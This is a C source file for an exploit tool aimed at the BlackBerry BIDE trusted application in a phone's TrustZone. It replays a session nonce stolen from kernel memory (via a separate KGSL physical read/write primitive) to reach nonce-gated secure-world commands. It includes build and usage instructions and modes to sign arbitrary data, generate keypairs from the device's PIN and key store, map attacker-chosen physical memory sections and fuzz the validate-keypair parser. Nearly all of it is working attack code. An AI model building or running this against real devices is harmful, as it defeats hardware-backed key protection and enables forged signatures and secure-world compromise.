// bide_probe.c - replay a stolen BIDE session nonce into the blackber TA.
//
// The kernel BIDE driver (drivers/bide/bide_tz.c) owns the TZ-issued session
// nonce in static ctx.tz.nonce {u8 session[64]; u64 counter}.  tz_call()
// overwrites cmd->nonce_hash with SHA-512(nonce_data_t) before qseecom_send.
// We read that struct through the KGSL physical R/W primitive, hash it on the
// host for counters 0..N-1, and here replay the hash from a userspace
// QSEECom client, reaching the nonce-gated BIDE parsers (2002 sign,
// 2005 validate-keypair) directly with arbitrary payloads.
//
// Build (aarch64, links the vendor lib):
//   aarch64-linux-android27-clang -O2 -o bide_probe bide_probe.c \
//     -L<pull> -l:libQSEEComAPI.so -llog -Wl,--allow-shlib-undefined \
//     -Wl,-rpath,/vendor/lib64
//
// Usage: bide_probe <hashes.bin> [cmd ...]
//   hashes.bin = N*64 bytes, SHA-512(session || counter_le64) for 0..N-1.
//   Default commands: 2005 (validate keypair), 2002 (sign data).
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <time.h>
#include <unistd.h>

struct QSEECom_handle;
extern int QSEECom_start_app(struct QSEECom_handle **handle, const char *path,
                             const char *app_name, uint32_t size);
extern int QSEECom_shutdown_app(struct QSEECom_handle **handle);
extern int QSEECom_send_cmd(struct QSEECom_handle *handle, void *send_buf,
                            uint32_t sbuf_len, void *rcv_buf, uint32_t rbuf_len);

#define SHA512_SIZE 64
#define MAX_HASHES  64
#define SBUF_SIZE   4096

/* bide_priv_key_store_t: version u32, iv[16], key_and_hash[32+64]. */
#define PRIV_STORE_SIZE 116
/* bide_validate_keypair_in_t: cmd, nonce_hash[64], public_key[65],
   padding[3], priv_store. */
#define VALIDATE_IN_SIZE (4 + 64 + 65 + 3 + PRIV_STORE_SIZE)      /* 252 */
/* bide_sign_data_in_t: cmd, nonce_hash[64], priv_store,
   report_hash[BASE64_LEN(32)+1 = 45]. */
#define SIGN_IN_SIZE     (4 + 64 + PRIV_STORE_SIZE + 45)          /* 229 */
/* bide_sign_data_out_t: status, report[1024], report_hash[32], sig[64]. */
#define SIGN_OUT_SIZE    (4 + 1024 + 32 + 64)                     /* 1124 */

#define TZ_BIDE_NONCE_HASH_MISMATCH 144

static volatile sig_atomic_t alarmed;
static void on_alarm(int s) { (void)s; alarmed = 1; }

static uint8_t hashes[MAX_HASHES][SHA512_SIZE];
static int nhash;

/* Physical address of a mapped user page via /proc/self/pagemap (root). */
static uint64_t va_to_phys(const void *p)
{
    long ps = sysconf(_SC_PAGESIZE);
    uint64_t e = 0;
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0)
        return 0;
    off_t off = ((uintptr_t)p / (uintptr_t)ps) * 8;
    if (pread(fd, &e, 8, off) != 8)
        e = 0;
    close(fd);
    uint64_t pfn = e & ((1ULL << 55) - 1);
    return (pfn << 12) | ((uintptr_t)p & ((uintptr_t)ps - 1));
}

static int send_one(struct QSEECom_handle *h, uint32_t cmd,
                    uint32_t counter_idx, const void *body, uint32_t body_len,
                    uint8_t *rsp, uint32_t rsp_len)
{
    static uint8_t sb[SBUF_SIZE];
    memset(sb, 0, sizeof(sb));
    *(uint32_t *)sb = cmd;
    memcpy(sb + 4, hashes[counter_idx], SHA512_SIZE);
    if (body && body_len)
        memcpy(sb + 4 + SHA512_SIZE, body, body_len);
    uint32_t slen = 4 + SHA512_SIZE + body_len;

    memset(rsp, 0, rsp_len);
    alarmed = 0;
    alarm(6);
    errno = 0;
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    int rc = QSEECom_send_cmd(h, sb, slen, rsp, rsp_len);
    clock_gettime(CLOCK_MONOTONIC, &t1);
    alarm(0);
    long ms = (t1.tv_sec - t0.tv_sec) * 1000 +
              (t1.tv_nsec - t0.tv_nsec) / 1000000;
    printf("cmd=%u ctr=%u rc=%d%s status=%u ms=%ld\n", cmd, counter_idx, rc,
           alarmed ? " ALARM" : "", *(uint32_t *)rsp, ms);
    if (getenv("BIDE_DUMP")) {
        int n = rsp_len < 1200 ? (int)rsp_len : 1200;
        for (int i = 0; i < n; i += 16) {
            printf("  %04x:", i);
            for (int j = 0; j < 16 && i + j < n; j++)
                printf(" %02x", rsp[i + j]);
            printf("  ");
            for (int j = 0; j < 16 && i + j < n; j++) {
                unsigned char c = rsp[i + j];
                putchar(c >= 0x20 && c < 0x7f ? c : '.');
            }
            putchar('\n');
        }
    }
    fflush(NULL);
    return rc;
}

/* 2001 generate-keypair.  Input: cmd, nonce_hash[64], pin[16],
 * bsis_priv_key_store[164] = 248.  Output: status, pkcs10[1024],
 * pkcs10_size @0x404, new priv_key_store @0x408 (1148).
 * The BSIS store and PIN are read on-device (root); they never leave it. */
static int run_keygen(struct QSEECom_handle *h, const char *bsis, const char *pin,
                      int nhash, const char *outpath)
{
    uint8_t ks[164];
    uint32_t pv = 0;
    int bf = open(bsis, O_RDONLY);
    if (bf < 0) { perror(bsis); return 1; }
    ssize_t bn = read(bf, ks, sizeof(ks));
    close(bf);
    int pf = open(pin, O_RDONLY);
    if (pf < 0) { perror(pin); return 1; }
    ssize_t pn = read(pf, &pv, sizeof(pv));
    close(pf);
    if (bn != (ssize_t)sizeof(ks) || pn != (ssize_t)sizeof(pv)) {
        printf("bsis=%zd pin=%zd (want 164/4)\n", bn, pn);
        return 1;
    }

    char pinstr[16];
    memset(pinstr, 0, sizeof(pinstr));
    snprintf(pinstr, sizeof(pinstr), "%X", pv);

    uint8_t body[SBUF_SIZE];
    memset(body, 0, sizeof(body));
    memcpy(body, pinstr, strlen(pinstr));
    memcpy(body + 16, ks, sizeof(ks));
    printf("keygen: pin formatted, bsis ok\n");

    uint8_t rsp[SBUF_SIZE];
    for (int idx = 0; idx < nhash; idx++) {
        int rc = send_one(h, 2001, idx, body, 16 + sizeof(ks), rsp, 1148);
        if (rc != 0) { printf("keygen transport rc=%d\n", rc); return 1; }
        uint32_t st = *(uint32_t *)rsp;
        if (st == TZ_BIDE_NONCE_HASH_MISMATCH)
            continue;
        uint32_t p10sz, storever;
        memcpy(&p10sz, rsp + 0x404, 4);
        memcpy(&storever, rsp + 0x408, 4);
        printf("keygen status=%u pkcs10_size=%u store_version=0x%x\n",
               st, p10sz, storever);
        if (st == 0) {
            int of = open(outpath, O_WRONLY | O_CREAT | O_TRUNC, 0600);
            if (of >= 0) {
                ssize_t z = write(of, rsp, 1148);
                (void)z;
                close(of);
                printf("wrote %s (0600)\n", outpath);
            }
        }
        return 0;
    }
    printf("keygen: no counter matched\n");
    return 1;
}

/* Case-file fuzz mode for 2005.  Record: u32 in_len, u8 pub[65], u8 pad[3],
 * u8 priv_store[116] (188 bytes).  in_len 0 means the well-formed 252. */
static int run_cases(struct QSEECom_handle *h, const char *path, int nhash)
{
    FILE *f = fopen(path, "rb");
    if (!f) { perror(path); return 1; }
    uint8_t rec[188];
    int ci = 0, idx = 0;
    while (fread(rec, 1, sizeof(rec), f) == sizeof(rec)) {
        uint32_t in_len;
        memcpy(&in_len, rec, 4);
        const uint8_t *pub = rec + 4;
        const uint8_t *pad = rec + 4 + 65;
        const uint8_t *ks = rec + 4 + 68;
        uint32_t ksver;
        memcpy(&ksver, ks, 4);

        uint8_t body[SBUF_SIZE];
        memset(body, 0, sizeof(body));
        memcpy(body, pub, 65);
        memcpy(body + 65, pad, 3);
        memcpy(body + 68, ks, 116);
        uint32_t body_len = 184;
        uint32_t total = in_len ? in_len : 252;
        if (total < 68) total = 68;
        if (total > 68 + body_len) total = 68 + body_len;
        body_len = total - 68;

        for (;;) {
            if (idx >= nhash) {
                printf("case %d: no counter left\n", ci);
                fclose(f);
                return 1;
            }
            uint8_t rsp[SBUF_SIZE];
            int rc = send_one(h, 2005, idx, body, body_len, rsp, 16);
            if (rc != 0) {
                printf("case %d: transport rc=%d, stopping\n", ci, rc);
                fclose(f);
                return 1;
            }
            uint32_t st = *(uint32_t *)rsp;
            if (st == TZ_BIDE_NONCE_HASH_MISMATCH) { idx++; continue; }
            printf("case %d len=%u pub0=%02x ksver=%08x status=%u\n",
                   ci, total, pub[0], ksver, st);
            fflush(NULL);
            if (st == 0) idx++;
            break;
        }
        ci++;
    }
    printf("cases: %d tested\n", ci);
    fclose(f);
    return 0;
}

/* Try hashes from *idx upward until the TA stops answering 144 (nonce
 * mismatch).  On a 144 we advance; on any other status we stop.  Successful
 * calls (status 0) advance the counter; an error after a matched nonce may
 * or may not, so only advance on status 0. */
static int run_cmd(struct QSEECom_handle *h, uint32_t cmd,
                   const uint8_t *body, uint32_t body_len, uint32_t rsp_len,
                   int *idx)
{
    uint8_t rsp[SBUF_SIZE];
    for (; *idx < nhash; (*idx)++) {
        int rc = send_one(h, cmd, *idx, body, body_len, rsp, rsp_len);
        if (rc != 0)
            return 0; /* ioctl failed/alarm: stop this command */
        uint32_t st = *(uint32_t *)rsp;
        if (st == TZ_BIDE_NONCE_HASH_MISMATCH)
            continue;
        printf("  -> cmd %u nonce accepted (status=%u, rsp dwords: "
               "%08x %08x %08x %08x)\n",
               cmd, st, ((uint32_t *)rsp)[0], ((uint32_t *)rsp)[1],
               ((uint32_t *)rsp)[2], ((uint32_t *)rsp)[3]);
        fflush(NULL);
        if (st == 0)
            (*idx)++; /* TA incremented the session counter */
        return 1;
    }
    printf("  -> cmd %u: no counter in 0..%d matched (wrong session?)\n",
           cmd, nhash - 1);
    return 0;
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        fprintf(stderr, "usage: %s <hashes.bin> [cmd ...]\n", argv[0]);
        return 2;
    }
    int fd = open(argv[1], O_RDONLY);
    if (fd < 0) { perror("hashes"); return 2; }
    ssize_t n = read(fd, hashes, sizeof(hashes));
    close(fd);
    if (n <= 0 || n % SHA512_SIZE) {
        fprintf(stderr, "bad hashes file (%zd bytes)\n", n);
        return 2;
    }
    nhash = n / SHA512_SIZE;
    printf("hashes: %d counters\n", nhash);

    signal(SIGALRM, on_alarm);

    struct QSEECom_handle *h = NULL;
    int sr = -1;
    static const char *apps[] = { "blackber", "blackberry" };
    for (size_t a = 0; a < sizeof(apps) / sizeof(apps[0]); a++) {
        sr = QSEECom_start_app(&h, "/firmware/image", apps[a], SBUF_SIZE);
        printf("start_app %s rc=%d h=%p errno=%d\n", apps[a], sr,
               (void *)h, errno);
        if (sr == 0 && h)
            break;
        h = NULL;
    }
    if (!h) { fprintf(stderr, "start_app failed\n"); return 1; }

    uint32_t cmds[16];
    int ncmd = 0;
    uint32_t version = 0xffffffffu;
    int fill = -1;
    uint32_t o_addr = 0, o_size = 0, o_flags = 0;
    int selfpage = 0, pubgen = 0, sbufphys = 0, keygen = 0;
    const char *privstore = NULL, *report = NULL, *cases = NULL;
    const char *bsis = NULL, *pinpath = NULL, *keyout = NULL;
    for (int i = 2; i < argc; i++) {
        if (!strcmp(argv[i], "--privstore") && i + 1 < argc)
            privstore = argv[++i];
        else if (!strcmp(argv[i], "--report") && i + 1 < argc)
            report = argv[++i];
        else if (!strcmp(argv[i], "--cases") && i + 1 < argc)
            cases = argv[++i];
        else if (!strcmp(argv[i], "--keygen"))
            keygen = 1;
        else if (!strcmp(argv[i], "--bsis") && i + 1 < argc)
            bsis = argv[++i];
        else if (!strcmp(argv[i], "--pin") && i + 1 < argc)
            pinpath = argv[++i];
        else if (!strcmp(argv[i], "--keyout") && i + 1 < argc)
            keyout = argv[++i];
        else if (!strcmp(argv[i], "--version") && i + 1 < argc)
            version = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--fill") && i + 1 < argc)
            fill = (int)strtol(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--addr") && i + 1 < argc)
            o_addr = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--size") && i + 1 < argc)
            o_size = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--flags") && i + 1 < argc)
            o_flags = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--selfpage"))
            selfpage = 1;
        else if (!strcmp(argv[i], "--pubgen"))
            pubgen = 1;
        else if (!strcmp(argv[i], "--sbuf"))
            sbufphys = 1;
        else if (argv[i][0] == '-' && argv[i][1] == '-')
            fprintf(stderr, "unknown option %s\n", argv[i]);
        else
            cmds[ncmd++] = (uint32_t)strtoul(argv[i], NULL, 0);
    }
    if (selfpage) {
        long ps = sysconf(_SC_PAGESIZE);
        volatile char *p = mmap(NULL, ps, PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p == MAP_FAILED) { perror("mmap"); return 1; }
        for (long i = 0; i < ps; i++)
            p[i] = (char)(0x5a + i);
        uint64_t entry = 0;
        int pm = open("/proc/self/pagemap", O_RDONLY);
        if (pm < 0) { perror("pagemap"); return 1; }
        off_t off = ((uintptr_t)p / (uintptr_t)ps) * 8;
        if (pread(pm, &entry, 8, off) != 8) { perror("pread pagemap"); return 1; }
        close(pm);
        uint64_t pfn = entry & ((1ULL << 55) - 1);
        o_addr = (uint32_t)(pfn << 12);
        o_size = (uint32_t)ps;
        printf("selfpage va=%p pagemap=%016llx pfn=%llu phys=%08x size=%u\n",
               (void *)p, (unsigned long long)entry,
               (unsigned long long)pfn, o_addr, o_size);
    }
    if (sbufphys && h) {
        /* struct QSEECom_handle: [0]=sbuf VA, [8]=sbuf len, [16]=fd,
           [28]=mode (0x14).  The sbuf is the ION buffer the lib registered
           with TZ; feed its physical address to add-section. */
        void *sbufva = *(void **)h;
        uint32_t sbufsz = *(uint32_t *)((char *)h + 8);
        uint64_t pa = va_to_phys(sbufva);
        uint64_t pa2 = va_to_phys((char *)sbufva + 4096);
        printf("sbuf va=%p len=%u phys=%08llx nextpage=%08llx contig=%d\n",
               sbufva, sbufsz, (unsigned long long)pa,
               (unsigned long long)pa2, pa2 == pa + 4096);
        for (int i = 0; i < 0x40; i += 4)
            printf("  h[%02x]=%08x\n", i, *(uint32_t *)((char *)h + i));
        if (pa && sbufsz >= 64 && sbufsz <= (16u << 20)) {
            o_addr = (uint32_t)pa;
            o_size = sbufsz;
        } else {
            printf("sbuf: implausible layout, not using\n");
        }
    }
    if (keygen) {
        if (!bsis || !pinpath) {
            printf("keygen needs --bsis PATH --pin PATH\n");
            return 2;
        }
        return run_keygen(h, bsis, pinpath, nhash,
                          keyout ? keyout : "/data/local/tmp/keygen_out.bin");
    }
    if (cases)
        return run_cases(h, cases, nhash);
    if (!ncmd) {
        cmds[ncmd++] = 2005; /* validate keypair (read-only) */
        cmds[ncmd++] = 2002; /* sign data */
    }

    int idx = 0;
    for (int i = 0; i < ncmd && idx < nhash; i++) {
        uint32_t cmd = cmds[i];
        uint8_t body[SBUF_SIZE];
        uint32_t body_len, rsp_len;
        int veroff = -1;
        memset(body, 0, sizeof(body));
        switch (cmd) {
        case 2005:
            body_len = VALIDATE_IN_SIZE - 4 - SHA512_SIZE;
            rsp_len = 16;
            veroff = 65 + 3; /* public_key[65] + padding[3] */
            break;
        case 2002:
            body_len = SIGN_IN_SIZE - 4 - SHA512_SIZE;
            rsp_len = SIGN_OUT_SIZE;
            veroff = 0;      /* priv_key_store.version */
            break;
        case 2000: /* add section */
            body_len = 112 - 4 - SHA512_SIZE;
            rsp_len = 16;
            break;
        case 2004: /* remove section */
            body_len = 76 - 4 - SHA512_SIZE;
            rsp_len = 16;
            break;
        default:
            body_len = 0;
            rsp_len = 64;
            break;
        }
        if (fill >= 0)
            memset(body, fill, body_len);
        if (version != 0xffffffffu && veroff >= 0)
            *(uint32_t *)(body + veroff) = version;
        if (privstore && (cmd == 2002 || cmd == 2005)) {
            int pfd = open(privstore, O_RDONLY);
            uint8_t ks[PRIV_STORE_SIZE];
            ssize_t got = pfd < 0 ? -1 : read(pfd, ks, sizeof(ks));
            if (pfd >= 0) close(pfd);
            if (got != (ssize_t)sizeof(ks)) {
                printf("privstore %s: read %zd (want %d)\n", privstore, got,
                       PRIV_STORE_SIZE);
            } else {
                uint32_t pv;
                memcpy(&pv, ks, 4);
                printf("privstore version=0x%x\n", pv);
                memcpy(body + (cmd == 2005 ? 68 : 0), ks, sizeof(ks));
            }
        }
        if (report && cmd == 2002) {
            size_t rl = strlen(report);
            if (rl > 44)
                rl = 44; /* report_hash[BASE64_LEN(32)+1], TA copies 44 */
            memcpy(body + PRIV_STORE_SIZE, report, rl);
        }
        if (pubgen && cmd == 2005) {
            /* NIST P-256 generator, uncompressed point (valid curve point). */
            static const uint8_t G[65] = {
                0x04,
                0x6b,0x17,0xd1,0xf2,0xe1,0x2c,0x42,0x47,
                0xf8,0xbc,0xe6,0xe5,0x63,0xa4,0x40,0xf2,
                0x77,0x03,0x7d,0x81,0x2d,0xeb,0x33,0xa0,
                0xf4,0xa1,0x39,0x45,0xd8,0x98,0xc2,0x96,
                0x4f,0xe3,0x42,0xe2,0xfe,0x1a,0x7f,0x9b,
                0x8e,0xe7,0xeb,0x4a,0x7c,0x0f,0x9e,0x16,
                0x2b,0xce,0x33,0x57,0x6b,0x31,0x5e,0xce,
                0xcb,0xb6,0x40,0x68,0x37,0xbf,0x51,0xf5,
            };
            memcpy(body, G, 65);
        }
        if (cmd == 2000 || cmd == 2004) {
            *(uint32_t *)(body + 0) = o_addr;
            *(uint32_t *)(body + 4) = o_size;
            if (cmd == 2000)
                *(uint32_t *)(body + 8) = o_flags;
        }
        run_cmd(h, cmd, body, body_len, rsp_len, &idx);
    }

    /* Do not shut the app down: the kernel BIDE driver owns it. */
    return 0;
}
